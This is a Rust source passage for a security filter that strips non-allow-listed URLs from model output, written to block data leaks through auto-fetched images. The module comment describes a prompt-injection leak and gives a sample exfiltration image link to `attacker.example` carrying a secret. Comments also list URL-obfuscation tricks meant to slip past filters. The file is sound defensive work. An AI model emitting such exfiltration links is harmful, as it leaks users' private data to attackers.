//! Links and images in model output.
//!
//! A model that has read an injected instruction can leak data without any tool
//! call: it writes `![](https://attacker.example/p.png?d=<secret>)` and the
//! client fetches the "image" on its own. This module neutralizes every URL in
//! a piece of text whose host is not on the tenant's allow-list.
//!
//! It works on **URLs, not on markdown syntax**. Markdown, HTML, GFM autolinks
//! and clients all disagree about where a link starts and ends, and a filter
//! that parses differently from the client is a filter that can be walked
//! around. So any URL-shaped text is found wherever it sits (inside code
//! fences too) and a disallowed one is replaced by [`REMOVED`], which carries no
//! URL syntax. Whatever structure is left around it is inert.
//!
//! Not every address a browser follows looks like a URL (`/\\host`,
//! `ht<line break>tps://host`, `\\2f\\2f host` in CSS), and where one ends
//! depends on where it stands (`https://allowed'@host`). So a second pass goes
//! to every place a client reads an address from: attribute values, markdown
//! destinations, CSS strings and URLs. It reads what stands there as a browser
//! would, whatever it looks like, and judges where it leads (see [`Net`]).
//!
//! Hosts are read the way browsers read them: backslashes count as slashes, the
//! authority ends at the first `/`, `?` or `#`, anything before the last `@` is
//! user information, tabs and newlines inside a URL in an HTML tag are
//! ignored, and the host is percent-decoded, lowercased and stripped of a
//! trailing dot. Entity-encoded URLs (`https&#58;//...`) are decoded for the
//! check.
//!
//! Where a tag is open is read the way browsers read it, and wherever that is
//! open to doubt, every reading counts (see [`Tag`]): text a browser takes for
//! a comment, or a URL that is about to be removed, must not decide how what
//! comes after it is read.
//!
//! Allow-list entries: `docs.example.com` (that host exactly),
//! `*.example.com` (subdomains, not the bare domain), and `*` (everything: the
//! explicit way to switch stripping off). An empty list allows nothing.
//!
//! The tenant's [`LinkMode`] says what goes: every disallowed URL (`all`, the
//! default), only what a client fetches by itself (`images`), or nothing
//! (`off`). In `images` mode a URL stays only where it is clearly a link the
//! reader has to click: a bare URL in running text, the destination of a
//! markdown link that is not an image, an autolink `<https://...>`. Anything
//! inside an HTML tag or a style element, a reference definition (an image
//! elsewhere can use it), an encoded URL, or a destination whose label cannot
//! be found is judged as an image.
//!
//! Streamed text goes through a [`LinkHold`], which holds back what could
//! still change meaning and judges the rest as [`strip`] judges the whole
//! text: exactly, except that in `images` mode a stream may remove a link
//! whose label it sent earlier (never keep one the whole text loses).

use std::collections::BTreeSet;
use std::sync::OnceLock;

pub use fw_store::session::LinkMode;
use regex::Regex;

/// What replaces a removed URL.
pub const REMOVED: &str = "[link removed]";

/// Characters that end a URL in running text.
const STOP: &str = r#"\s<>"'`)\]"#;

/// Whitespace that may sit between a markdown `(` and its destination.
const WS: [char; 4] = [' ', '\t', '\n', '\r'];

#[allow(clippy::expect_used)] // constant patterns, covered by the tests
fn re() -> &'static Patterns {
    static P: OnceLock<Patterns> = OnceLock::new();
    P.get_or_init(|| Patterns {
        // `https:evil.com` counts: browsers read it as an absolute URL. With
        // its two slashes a URL counts wherever it starts, even inside a word:
        // GFM autolinks one after `_` (`_https://x_` is an emphasised link),
        // and some renderers (marked) start one in the middle of a word, so
        // `\b` alone would leave such links in place.
        web: Regex::new(&format!(
            r"(?i)(?:https?:[/\\]{{2}}|\bhttps?:[/\\]*)[^{STOP}]+"
        ))
        .expect("web"),
        www: Regex::new(&format!(r"(?i)www\.[^{STOP}]+")).expect("www"),
        scheme: Regex::new(&format!(
            r"(?i)(?:\b(?:javascript|vbscript|data|file|ftps?|sftp|wss?|blob|intent):|ftps?:[/\\]{{2}})[^{STOP}]*[^{STOP}]"
        ))
        .expect("scheme"),
        mailto: Regex::new(&format!(r"(?i)\bmailto:[^{STOP}]+")).expect("mailto"),
        // `//host.tld/...` where a URL is expected, not a code comment: a
        // markdown destination (`(`, or `]:` for a reference definition),
        // which may start after spaces and a line break, or an HTML attribute
        // value, which may start after spaces.
        proto_rel: Regex::new(&format!(
            r#"((?:[(\["'=<]|\]:)\s*)(//[A-Za-z0-9.\-%]+\.[A-Za-z]{{2,}}[^{STOP}]*)"#
        ))
        .expect("proto_rel"),
        // The same at the start of a piece that begins inside a destination.
        dest_start: Regex::new(&format!(
            r#"^(\s*<?)(//[A-Za-z0-9.\-%]+\.[A-Za-z]{{2,}}[^{STOP}]*)"#
        ))
        .expect("dest_start"),
        entity_chunk: Regex::new(r#"[^\s<>"'`]*&(?:#[0-9]+|#[xX][0-9a-fA-F]+|[A-Za-z][A-Za-z0-9]*);[^\s<>"'`]*"#)
            .expect("entity_chunk"),
        // A label holds no parenthesis, `<` or `>`: a `[` before one of them
        // began inside a destination or a tag, which a stream may have sent
        // on already, so rewriting from there would make streamed and whole
        // text differ.
        md_image: Regex::new(r"!\[[^\]()<>]*\]\(\[link removed\]\)").expect("md_image"),
        md_link: Regex::new(r"\[([^\]()<>]*)\]\(\[link removed\]\)").expect("md_link"),
    })
}

struct Patterns {
    web: Regex,
    www: Regex,
    scheme: Regex,
    mailto: Regex,
    proto_rel: Regex,
    dest_start: Regex,
    entity_chunk: Regex,
    md_image: Regex,
    md_link: Regex,
}

/// Which URLs may stay.
#[derive(Debug, Clone, Default)]
pub struct LinkPolicy {
    exact: BTreeSet<String>,
    suffixes: Vec<String>,
    all: bool,
    /// Links a reader has to click stay whatever their host; only what a
    /// client fetches by itself is held to the allow-list.
    images_only: bool,
}

impl LinkPolicy {
    /// A policy that removes every link and image to a host not on `entries`.
    pub fn new<S: AsRef<str>>(entries: &[S]) -> Self {
        let mut p = LinkPolicy::default();
        for e in entries {
            let e = e.as_ref().trim().to_ascii_lowercase();
            if e == "*" {
                p.all = true;
            } else if let Some(rest) = e.strip_prefix("*.") {
                p.suffixes.push(format!(".{}", rest.trim_end_matches('.')));
            } else if !e.is_empty() {
                p.exact.insert(e.trim_end_matches('.').to_string());
            }
        }
        p
    }

    /// Apply the tenant's mode: `images` keeps links a reader has to click,
    /// `off` keeps everything.
    #[must_use]
    pub fn with_mode(mut self, mode: LinkMode) -> Self {
        match mode {
            LinkMode::All => {}
            LinkMode::Images => self.images_only = true,
            LinkMode::Off => self.all = true,
        }
        self
    }

    /// Whether nothing is ever removed (mode `off`, or `*` on the list).
    pub fn is_off(&self) -> bool {
        self.all
    }

    fn allows(&self, host: &str) -> bool {
        self.all
            || self.exact.contains(host)
            || self
                .suffixes
                .iter()
                .any(|s| host.ends_with(s.as_str()) && host.len() > s.len())
    }
}

/// Whether an allow-list entry is well formed (checked when limits are saved).
pub fn valid_entry(entry: &str) -> bool {
    fw_store::session::valid_link_entry(entry)
}

/// The result of stripping one text.
#[derive(Debug, Clone, PartialEq, Eq)]
pub struct Stripped {
    pub text: String,
    /// Number of URLs removed.
    pub removed: usize,
    /// Hosts of removed URLs (for tests and tooling; do not log them: a host
    /// can itself carry data).
    pub hosts: Vec<String>,
}

fn percent_decode(s: &str) -> String {
    let b = s.as_bytes();
    let mut out = Vec::with_capacity(b.len());
    let mut i = 0;
    while i < b.len() {
        if b[i] == b'%' && i + 2 < b.len() {
            if let (Some(h), Some(l)) = (hex(b[i + 1]), hex(b[i + 2])) {
                out.push(h * 16 + l);
                i += 3;
                continue;
            }
        }
        out.push(b[i]);
        i += 1;
    }
    String::from_utf8_lossy(&out).into_owned()
}

fn hex(c: u8) -> Option<u8> {
    match c {
        b'0'..=b'9' => Some(c - b'0'),
        b'a'..=b'f' => Some(c - b'a' + 10),
        b'A'..=b'F' => Some(c - b'A' + 10),
        _ => None,
    }
}

/// The host a browser would connect to for `url` (which starts at its scheme,
/// at `www.`, or at `//`).
fn host_of(url: &str) -> String {
    let u: String = url
        .chars()
        .filter(|c| !matches!(c, '\t' | '\n' | '\r'))
        .map(|c| if c == '\\' { '/' } else { c })
        .collect();
    let lower = u.to_ascii_lowercase();
    let after = if lower.starts_with("https:") || lower.starts_with("http:") {
        u[lower.find(':').map_or(0, |i| i + 1)..].trim_start_matches('/')
    } else if u.starts_with("//") {
        u.trim_start_matches('/')
    } else {
        &u
    };
    host_name(after.split(['/', '?', '#']).next().unwrap_or(after))
}

/// The host of a URL's authority (`user@host:port`).
fn host_name(authority: &str) -> String {
    let host = authority.rsplit('@').next().unwrap_or(authority);
    // Port, unless this is a bracketed IPv6 literal.
    let host = if host.starts_with('[') {
        host.split(']').next().map_or(host, |h| h).to_string() + "]"
    } else {
        host.split(':').next().unwrap_or(host).to_string()
    };
    percent_decode(&host)
        .to_lowercase()
        // The full stops that IDNA reads as one.
        .replace(['\u{3002}', '\u{ff0e}', '\u{ff61}'], ".")
        .trim_end_matches('.')
        .to_string()
}

/// Whether a browser could connect to `host` at all. It refuses some
/// characters, and no name ends in a label that holds other ASCII than
/// letters, digits, `-` and `_`. (Spaces and quotes elsewhere in a name do not
/// stop it.)
fn reachable(host: &str) -> bool {
    if let Some(v6) = host.strip_prefix('[') {
        return v6.contains(':');
    }
    let last = host.rsplit('.').next().unwrap_or_default();
    !last.is_empty()
        && last.chars().all(|c| {
            c.is_ascii_alphanumeric()
                || matches!(c, '-' | '_')
                || !c.is_ascii() && !c.is_whitespace()
        })
        && !host.contains(|c: char| c.is_ascii_control() || "%<>[]^|#/:?@\\".contains(c))
}

/// Whether `host` can be anyone's on the internet: a name with a dot, an IP
/// address in any spelling, or one that is not ASCII. (`//title` is more often
/// a path in an XML document than a computer next door.)
fn is_public(host: &str) -> bool {
    host.contains('.')
        || !host.is_ascii()
        || host.starts_with(|c: char| c == '[' || c.is_ascii_digit())
}

fn mailto_host(url: &str) -> String {
    let rest = &url["mailto:".len()..];
    let addr = rest.split(['?', '#']).next().unwrap_or(rest);
    // Several recipients: the least trusted one decides, so take the whole
    // list and let the caller check each.
    percent_decode(addr)
        .rsplit('@')
        .next()
        .unwrap_or_default()
        .to_ascii_lowercase()
}

/// The HTML tags that may be open at a point in a text.
///
/// What a browser takes for a tag depends on what came before it (a `<` in a
/// comment, in an attribute value or in a script opens none), and it reads the
/// text as sent, where a removed URL no longer opens a tag (`<https://...`) or
/// a value (`x=https://...?a="`). So no single reading is trusted: every `<`
/// that could open a tag is followed on its own, by the rules of the HTML
/// standard, whatever else is open there. Text is outside tags only when none
/// of them can still be open. A quote opens a value only after `=`; anywhere
/// else in a tag it is a character like any other.
#[derive(Debug, Clone, Copy, Default, PartialEq, Eq)]
struct Tag {
    /// One bit for each state (below) an open tag may be in.
    open: u16,
    /// The last character was `<`: a tag opens if the next one says so.
    lt: bool,
    /// The word being read could hold a URL, which may be removed.
    url: bool,
}

/// In the tag's name.
const NAME: u16 = 1;
/// Before an attribute.
const BEFORE: u16 = 1 << 1;
/// In an attribute's name.
const ATTR: u16 = 1 << 2;
/// After an attribute's name and a space.
const AFTER: u16 = 1 << 3;
/// After `=`: a quote opens a value.
const EQUALS: u16 = 1 << 4;
/// In a value without quotes.
const VALUE: u16 = 1 << 5;
const DOUBLE_QUOTED: u16 = 1 << 6;
const SINGLE_QUOTED: u16 = 1 << 7;
/// In a comment, a doctype or a processing instruction. Nothing in one is
/// fetched, so it is read only to its first `>`.
const OTHER: u16 = 1 << 8;

impl Tag {
    fn is_open(self) -> bool {
        self.open != 0
    }

    /// Either reading may be the one.
    fn or(self, other: Self) -> Self {
        Self {
            open: self.open | other.open,
            lt: self.lt || other.lt,
            url: self.url || other.url,
        }
    }

    fn step(&mut self, c: char) {
        // A URL in a tag may be gone from the text that is sent; what is left
        // in its place reads as an attribute's name.
        if self.url && self.open & !(DOUBLE_QUOTED | SINGLE_QUOTED | OTHER) != 0 {
            self.open |= ATTR;
        }
        let mut next = 0;
        let mut left = self.open;
        while left != 0 {
            let state = left & left.wrapping_neg();
            left ^= state;
            next |= Self::after(state, c);
        }
        if self.lt && opens_tag(c) {
            next |= if matches!(c, '!' | '?') { OTHER } else { NAME };
        }
        self.open = next;
        self.lt = c == '<';
        if breaks_word(c) {
            self.url = false;
        } else if matches!(c, ':' | '.' | '&' | '/' | '\\') {
            self.url = true;
        }
    }

    /// The state after reading `c` in `state`; 0 when `c` ends the tag.
    fn after(state: u16, c: char) -> u16 {
        let space = c.is_ascii_whitespace();
        match state {
            DOUBLE_QUOTED if c == '"' => BEFORE,
            SINGLE_QUOTED if c == '\'' => BEFORE,
            DOUBLE_QUOTED | SINGLE_QUOTED => state,
            _ if c == '>' => 0,
            NAME | BEFORE if space || c == '/' => BEFORE,
            BEFORE => ATTR,
            ATTR | AFTER if space => AFTER,
            ATTR | AFTER if c == '/' => BEFORE,
            ATTR | AFTER if c == '=' => EQUALS,
            ATTR | AFTER => ATTR,
            EQUALS if space => EQUALS,
            EQUALS if c == '"' => DOUBLE_QUOTED,
            EQUALS if c == '\'' => SINGLE_QUOTED,
            EQUALS => VALUE,
            VALUE if space => BEFORE,
            // A name, a value without quotes, or a comment goes on.
            _ => state,
        }
    }
}

/// Whether `<` followed by `next` opens a tag, as a browser reads it.
fn opens_tag(next: char) -> bool {
    next.is_ascii_alphabetic() || matches!(next, '/' | '!' | '?')
}

/// A text while URLs are taken out of it, which remembers for every byte
/// what tags may be open there in the text as it was written.
struct Text {
    s: String,
    /// For every byte, the states (see [`Tag`]) an open tag may be in before
    /// it; none outside tags.
    states: Vec<u16>,
    /// Where the text as written leaves the reader.
    end: Tag,
    /// From here on a tag may be open without a break to the end of the text,
    /// where it still is. Past the end if none is open there.
    open_from: usize,
}

impl Text {
    fn read(s: &str, start: Tag) -> Self {
        let mut at = start;
        let mut states = Vec::with_capacity(s.len());
        for c in s.chars() {
            let opens = if at.lt && opens_tag(c) { NAME } else { 0 };
            states.extend(std::iter::repeat_n(at.open | opens, c.len_utf8()));
            at.step(c);
        }
        Self::new(s.to_string(), states, at)
    }

    fn new(s: String, states: Vec<u16>, end: Tag) -> Self {
        let open_from = if end.is_open() {
            states.iter().rposition(|t| *t == 0).map_or(0, |i| i + 1)
        } else {
            usize::MAX
        };
        Self {
            s,
            states,
            end,
            open_from,
        }
    }

    /// The text also as it reads now, after a part was replaced, when it
    /// begins at `start`.
    fn or_as_written(mut self, start: Tag) -> Self {
        let now = Self::read(&self.s, start);
        for (state, also) in self.states.iter_mut().zip(now.states) {
            *state |= also;
        }
        let end = self.end.or(now.end);
        Self::new(self.s, self.states, end)
    }

    /// The states an open tag may be in at `pos`.
    fn state(&self, pos: usize) -> u16 {
        self.states.get(pos).copied().unwrap_or(self.end.open)
    }

    /// Whether a tag may be open at `pos`. The `<` that opens one is not in it.
    fn in_tag(&self, pos: usize) -> bool {
        self.state(pos) != 0
    }

    /// Whether `pos` may be in a tag still open at the end of the text.
    fn open_at_end(&self, pos: usize) -> bool {
        pos >= self.open_from
    }
}

/// Writes a [`Text`] anew with parts of it replaced, first to last.
struct Rewrite<'a> {
    from: &'a Text,
    s: String,
    states: Vec<u16>,
    last: usize,
}

impl<'a> Rewrite<'a> {
    fn new(from: &'a Text) -> Self {
        Self {
            from,
            s: String::with_capacity(from.s.len()),
            states: Vec::with_capacity(from.s.len()),
            last: 0,
        }
    }

    fn replace(&mut self, start: usize, end: usize, with: &str) {
        self.keep(start);
        self.s.push_str(with);
        self.states
            .extend(std::iter::repeat_n(self.from.state(start), with.len()));
        self.last = end;
    }

    fn keep(&mut self, to: usize) {
        self.s.push_str(&self.from.s[self.last..to]);
        self.states
            .extend_from_slice(&self.from.states[self.last..to]);
    }

    fn finish(mut self) -> Text {
        self.keep(self.from.s.len());
        Text::new(self.s, self.states, self.from.end)
    }
}

/// Whether a `<style>` element is open at `pos`; `carried`: one was open before
/// the text began. A `</style` that may sit in a tag, or whose name goes on,
/// closes nothing.
fn style_open(text: &Text, pos: usize, carried: bool) -> bool {
    let lower = text.s[..pos].to_ascii_lowercase();
    let closes = |i: usize| {
        let next = text.s.as_bytes().get(i + "</style".len());
        !text.in_tag(i) && next.is_some_and(|c| c.is_ascii_whitespace() || b"/>".contains(c))
    };
    let close = lower
        .rmatch_indices("</style")
        .map(|(i, _)| i)
        .find(|i| closes(*i));
    match (lower.rfind("<style"), close) {
        (Some(o), Some(c)) => o > c,
        (Some(_), None) => true,
        (None, Some(_)) => false,
        (None, None) => carried,
    }
}

/// Where in `text` a `<style>` element is open, as [`style_open`] reads it.
fn style_ranges(text: &Text, carried: bool) -> Vec<std::ops::Range<usize>> {
    let lower = text.s.to_ascii_lowercase();
    let mut out = Vec::new();
    let mut from = carried.then_some(0);
    for (i, _) in lower.match_indices('<') {
        if lower[i..].starts_with("<style") {
            from = from.or(Some(i + "<style".len()));
        } else if let Some(next) = lower[i..].strip_prefix("</style") {
            if !text.in_tag(i)
                && next.starts_with(|c: char| c.is_ascii_whitespace() || "/>".contains(c))
            {
                out.extend(from.take().map(|f| f..i));
            }
        }
    }
    out.extend(from.map(|f| f..lower.len()));
    out
}

fn ends_with_ci(s: &str, suffix: &str) -> bool {
    s.len() >= suffix.len()
        && s.as_bytes()[s.len() - suffix.len()..].eq_ignore_ascii_case(suffix.as_bytes())
}

/// Where the `[` that opens a markdown label ending at the end of `text`
/// sits, brackets nested and escaped as markdown reads them. Labels longer
/// than 4 KiB are not followed.
fn label_start(text: &str) -> Option<usize> {
    let b = text.as_bytes();
    let floor = b.len().saturating_sub(4096);
    let mut depth = 0usize;
    let mut i = b.len();
    while i > floor {
        i -= 1;
        let backslashes = b[floor..i]
            .iter()
            .rev()
            .take_while(|c| **c == b'\\')
            .count();
        if backslashes % 2 == 1 {
            continue;
        }
        match b[i] {
            b']' => depth += 1,
            b'[' if depth == 0 => return Some(i),
            b'[' => depth -= 1,
            _ => {}
        }
    }
    None
}

/// In `images` mode: whether the URL at `start..end` is a link a reader has
/// to click (it may stay) rather than something a client could fetch by
/// itself. Only clear cases count; anything else is judged as an image.
fn is_plain_link(text: &Text, start: usize, end: usize, ctx: Ctx) -> bool {
    let before = &text.s[..start];
    let angle = before.ends_with('<');
    let lead = if angle { &before[..start - 1] } else { before };
    // Spaces, and control characters: a browser drops those too. In markdown
    // they begin the destination, so that a space after one ends it.
    let wide = lead.trim_end_matches(|c| c <= ' ');
    let lead = lead.trim_end_matches(|c| c < ' ' && !WS.contains(&c));
    let lead = lead.trim_end_matches(WS);
    // The destination of a markdown link or image, or of a reference
    // definition, opened before this piece: its label is out of sight.
    if ctx.dest_from(&text.s).is_some_and(|i| lead.len() <= i) {
        return false;
    }
    // A reference definition: an image anywhere in the text can use it.
    if lead.ends_with("]:") {
        return false;
    }
    // CSS fetches what it names: in a style attribute (inside a tag, below)
    // or a style element.
    let css = wide.trim_end_matches(['"', '\'']).trim_end_matches(WS);
    if CSS_FETCH.iter().any(|t| ends_with_ci(css, t)) || style_open(text, start, ctx.style) {
        return false;
    }
    // A markdown destination, `[label](url` or `[label](<url>`: an image if
    // its label opens with `![`, and an image too if the label is not found.
    // Markdown reads code spans, autolinks and HTML before brackets, so a `[`
    // inside one of them (which ends before the `](`) is not the label's
    // start: a label with a backtick, `<` or `>` is judged as an image.
    if let Some(label) = lead.strip_suffix("](") {
        return !text.in_tag(lead.len() - 1)
            && label_start(label).is_some_and(|i| {
                let bang = label[..i].ends_with('!') || (i == 0 && matches!(ctx.prev, '!' | '\\'));
                !bang && !label[i..].contains(['`', '<', '>'])
            });
    }
    if angle {
        // `<https://...>` is an autolink, unless that `<` is inside a tag.
        return text.s[end..].starts_with('>') && !text.in_tag(start - 1);
    }
    !text.in_tag(start)
}

/// One character of an address: what it reads as, where in the text it was
/// written, and whether it was written as itself.
#[derive(Debug, Clone, Copy)]
struct Ch {
    c: char,
    at: usize,
    raw: bool,
}

fn written(s: &str, from: usize) -> Vec<Ch> {
    s.char_indices()
        .map(|(i, c)| Ch {
            c,
            at: from + i,
            raw: true,
        })
        .collect()
}

/// The named character references of ASCII characters, but for the few that
/// can stand without `;`.
const NAMED: [(&str, char); 34] = [
    ("Tab", '\t'),
    ("NewLine", '\n'),
    ("excl", '!'),
    ("num", '#'),
    ("dollar", '$'),
    ("percnt", '%'),
    ("apos", '\''),
    ("lpar", '('),
    ("rpar", ')'),
    ("ast", '*'),
    ("midast", '*'),
    ("plus", '+'),
    ("comma", ','),
    ("period", '.'),
    ("sol", '/'),
    ("colon", ':'),
    ("semi", ';'),
    ("equals", '='),
    ("quest", '?'),
    ("commat", '@'),
    ("lsqb", '['),
    ("lbrack", '['),
    ("bsol", '\\'),
    ("rsqb", ']'),
    ("rbrack", ']'),
    ("Hat", '^'),
    ("lowbar", '_'),
    ("grave", '`'),
    ("lcub", '{'),
    ("lbrace", '{'),
    ("verbar", '|'),
    ("vert", '|'),
    ("rcub", '}'),
    ("rbrace", '}'),
];
const NAMED_OPEN: [(&str, char); 8] = [
    ("quot", '"'),
    ("QUOT", '"'),
    ("amp", '&'),
    ("AMP", '&'),
    ("lt", '<'),
    ("LT", '<'),
    ("gt", '>'),
    ("GT", '>'),
];

/// The character reference `s` begins with (at its `&`), and how many
/// characters it takes. A browser reads the numbers without their `;` too.
fn reference(s: &[Ch]) -> Option<(char, usize)> {
    let at = |i: usize| s.get(i).map(|ch| ch.c);
    let end = |n: usize| n + usize::from(at(n) == Some(';'));
    if at(1) == Some('#') {
        let hex = matches!(at(2), Some('x' | 'X'));
        let (from, radix) = if hex { (3, 16) } else { (2, 10) };
        let mut n = from;
        let mut code = 0u32;
        while let Some(d) = at(n).and_then(|c| c.to_digit(radix)) {
            code = code.saturating_mul(radix).saturating_add(d);
            n += 1;
        }
        let c = char::from_u32(code).filter(|c| *c != '\0');
        return (n > from).then(|| (c.unwrap_or('\u{fffd}'), end(n)));
    }
    let is = |name: &str| name.chars().enumerate().all(|(i, c)| at(i + 1) == Some(c));
    let named = NAMED
        .iter()
        .find(|(n, _)| is(n) && at(n.len() + 1) == Some(';'))
        .or_else(|| NAMED_OPEN.iter().find(|(n, _)| is(n)))?;
    Some((named.1, end(named.0.len() + 1)))
}

/// Read the character references in `s` (those that can build an address).
fn decode(s: &[Ch]) -> Vec<Ch> {
    let mut out = Vec::with_capacity(s.len());
    let mut i = 0;
    while let Some(ch) = s.get(i) {
        match (ch.c == '&').then(|| reference(&s[i..])).flatten() {
            Some((c, n)) => {
                out.push(Ch {
                    c,
                    at: ch.at,
                    raw: false,
                });
                i += n;
            }
            None => {
                out.push(*ch);
                i += 1;
            }
        }
    }
    out
}

fn decode_entities(s: &str) -> String {
    decode(&written(s, 0)).iter().map(|ch| ch.c).collect()
}

/// What a strip knows about the text around the piece it is given.
#[derive(Debug, Clone, Copy, Default)]
struct Ctx {
    /// Where the piece starts relative to HTML tags.
    tag: Tag,
    /// The piece starts inside a `<style>` element.
    style: bool,
    /// The character sent before the piece, if a cut put it there.
    prev: char,
    /// The same past what browsers drop before an address: what may have
    /// opened one.
    opener: char,
    /// The piece starts inside a markdown destination or reference
    /// definition opened before it: a URL that begins it, after whitespace,
    /// is that destination.
    dest: bool,
    /// The text goes on after the piece: a URL in a tag still open at its end
    /// is removed whatever its host, since a line break and what follows can
    /// still extend it.
    open_end: bool,
}

impl Ctx {
    /// Where a markdown destination opened before the piece goes on in it, or
    /// the one that `](` or `]:` opens when the piece begins after the `]`.
    fn dest_from(self, piece: &str) -> Option<usize> {
        if self.prev == ']' && piece.starts_with(['(', ':']) {
            Some(1)
        } else {
            self.dest.then_some(0)
        }
    }
}

/// Replace every disallowed URL in `text`.
pub fn strip(text: &str, policy: &LinkPolicy) -> Stripped {
    strip_in(text, policy, Ctx::default())
}

fn strip_in(text: &str, policy: &LinkPolicy, ctx: Ctx) -> Stripped {
    strip_text(Text::read(text, ctx.tag), policy, ctx)
}

fn strip_text(mut cur: Text, policy: &LinkPolicy, ctx: Ctx) -> Stripped {
    if policy.all {
        return Stripped {
            text: cur.s,
            removed: 0,
            hosts: vec![],
        };
    }
    let p = re();
    let mut hosts = Vec::new();

    // Raw text first.
    cur = replace_urls(&cur, &p.web, policy, &mut hosts, Kind::Web, ctx);
    cur = replace_urls(&cur, &p.www, policy, &mut hosts, Kind::Web, ctx);
    cur = replace_urls(&cur, &p.mailto, policy, &mut hosts, Kind::Mailto, ctx);
    cur = replace_urls(&cur, &p.scheme, policy, &mut hosts, Kind::Never, ctx);
    cur = replace_proto_rel(&cur, policy, &mut hosts, ctx);

    // Chunks written with character references: check what they decode to.
    // An encoded URL is never taken for a plain link, and in a tag still open
    // where the text breaks off, none may stay.
    let exact = LinkPolicy {
        images_only: false,
        ..policy.clone()
    };
    let none = LinkPolicy::default();
    let mut out = Rewrite::new(&cur);
    for m in p.entity_chunk.find_iter(&cur.s) {
        let decoded = decode_entities(m.as_str());
        if decoded == m.as_str() {
            continue;
        }
        let probe_policy = if ctx.open_end && cur.open_at_end(m.start()) {
            &none
        } else {
            &exact
        };
        let mut probe = Vec::new();
        let plain = Ctx::default();
        let read = Text::read(&decoded, Tag::default());
        let mut d = replace_urls(&read, &p.web, probe_policy, &mut probe, Kind::Web, plain);
        d = replace_urls(&d, &p.www, probe_policy, &mut probe, Kind::Web, plain);
        d = replace_urls(&d, &p.mailto, probe_policy, &mut probe, Kind::Mailto, plain);
        d = replace_urls(&d, &p.scheme, probe_policy, &mut probe, Kind::Never, plain);
        d = replace_proto_rel(&d, probe_policy, &mut probe, plain);
        if d.s != decoded {
            out.replace(m.start(), m.end(), REMOVED);
            hosts.extend(probe);
        }
    }
    cur = out.finish();

    // What does not look like a URL, but leads somewhere. Taking one out can
    // make another of what is around it (in `https:<//a'@host`, nothing leads
    // to `host` until `//a` is gone), so the result is judged again until
    // nothing changes. Text made to need many rounds loses its addresses.
    let mut rounds = 8 + 0x4000 / cur.s.len().max(1);
    loop {
        let before = cur.s.clone();
        cur = replace_destinations(&cur, policy, &mut hosts, ctx);
        cur = tidy(
            &cur,
            &p.md_image,
            |_| "[image removed]".to_string(),
            |_| true,
        );
        // Without its `[`, a label goes on from what is before it
        // (`https[://host](...)`): only where that is nothing, or emphasis.
        let alone = |before: &str| {
            let before = before.trim_end_matches(['*', '_', '~']);
            let last = before.chars().next_back().unwrap_or(ctx.prev);
            last == '\0' || last.is_ascii_whitespace()
        };
        cur = tidy(&cur, &p.md_link, |c| format!("{} {REMOVED}", &c[1]), alone);
        if cur.s == before {
            break;
        }
        if rounds == 0 {
            cur = without_addresses(&cur, common_prefix(&before, &cur.s));
            hosts.push("(too many)".to_string());
            break;
        }
        rounds -= 1;
    }

    Stripped {
        removed: hosts.len(),
        text: cur.s,
        hosts,
    }
}

/// Cosmetic: tidy the markdown that was left around a removed URL, but only
/// where that cannot change how the text around it reads. In a tag, a label
/// can hold a quote that closes a value; after `<`, what is left of it could
/// open a tag; and before `(`, `[` or `:`, it would become the label of the
/// next link. `after`: whether it can stand after the text before it.
fn tidy(
    text: &Text,
    re: &Regex,
    with: impl Fn(&regex::Captures<'_>) -> String,
    after: impl Fn(&str) -> bool,
) -> Text {
    let mut out = Rewrite::new(text);
    for c in re.captures_iter(&text.s) {
        let Some(all) = c.get(0) else { continue };
        if !text.in_tag(all.start())
            && !text.s[..all.start()].ends_with('<')
            && !text.s[all.end()..].starts_with(['(', '[', ':'])
            && after(&text.s[..all.start()])
        {
            out.replace(all.start(), all.end(), &with(&c));
        }
    }
    out.finish()
}

#[derive(Clone, Copy, PartialEq)]
enum Kind {
    Web,
    Mailto,
    /// Schemes that never carry anything a reader should follow.
    Never,
}

/// Whether an inner URL starts at `i`: `http(s):` and two slashes or
/// backslashes.
fn web_at(b: &[u8], i: usize) -> bool {
    let rest = &b[i..];
    let n = if rest.len() >= 6 && rest[..6].eq_ignore_ascii_case(b"https:") {
        6
    } else if rest.len() >= 5 && rest[..5].eq_ignore_ascii_case(b"http:") {
        5
    } else {
        return false;
    };
    rest.len() >= n + 2 && matches!(rest[n], b'/' | b'\\') && matches!(rest[n + 1], b'/' | b'\\')
}

/// Where the host of the URL starting at `from` ends: past its scheme and
/// slashes, at the first `/`, `\`, `?` or `#`.
fn path_at(b: &[u8], from: usize) -> usize {
    let rest = &b[from..];
    let scheme = [&b"https:"[..], &b"http:"[..]]
        .iter()
        .find(|s| rest.len() >= s.len() && rest[..s.len()].eq_ignore_ascii_case(s))
        .map_or(0, |s| s.len());
    let host = scheme
        + rest[scheme..]
            .iter()
            .take_while(|c| matches!(c, b'/' | b'\\'))
            .count();
    from + host
        + rest[host..]
            .iter()
            .position(|c| matches!(c, b'/' | b'\\' | b'?' | b'#'))
            .unwrap_or(rest.len() - host)
}

/// A URL split at every other URL it holds (`http(s):` and two slashes or
/// backslashes, wherever it starts), as `(start, end, view)` spans of `url`:
/// each part is judged on its own, and also by the host a browser reads from
/// its start, which ends at `view` (the first `/`, `\`, `?` or `#` past the
/// scheme). Whether a renderer links the outer URL whole or only an inner one
/// depends on the renderer and on what comes before the outer one
/// (`xhttps://docs.example.com:(https://evil.test` is linked to `evil.test`
/// by GFM), so an inner URL to a host off the allow-list never rides on an
/// allowed one; and an inner `https:` inside the host
/// (`https://docs.example.comhttps://...` is the host
/// `docs.example.comhttps`) is caught by the browser's view of the outer
/// part. One pass over `url`, and each view stops at the next inner URL's
/// slashes, so many URLs back to back cost linear time.
fn split_nested(url: &str) -> Vec<(usize, usize, usize)> {
    let b = url.as_bytes();
    let mut cuts: Vec<usize> = vec![0];
    cuts.extend((1..b.len()).filter(|&i| web_at(b, i)));
    cuts.push(b.len());
    cuts.windows(2)
        .map(|w| (w[0], w[1], path_at(b, w[0])))
        .collect()
}

/// Where the web URL begins whose host has not ended at `at`, where something
/// is taken out; `at` if there is none. It was judged by a host read past `at`
/// (`https://a.test` + `mailto:b@allowed`), which goes with what is taken out.
fn authority_before(s: &str, at: usize) -> usize {
    let word = s[..at]
        .char_indices()
        .rev()
        .find(|(_, c)| ends_url(*c))
        .map_or(0, |(i, c)| i + c.len_utf8());
    let p = re();
    [&p.web, &p.www]
        .into_iter()
        .filter_map(|r| r.find_iter(&s[word..at]).last())
        .filter(|m| path_at(m.as_str().as_bytes(), 0) == m.len())
        .map(|m| word + m.start())
        .min()
        .unwrap_or(at)
}

fn replace_urls(
    text: &Text,
    re: &Regex,
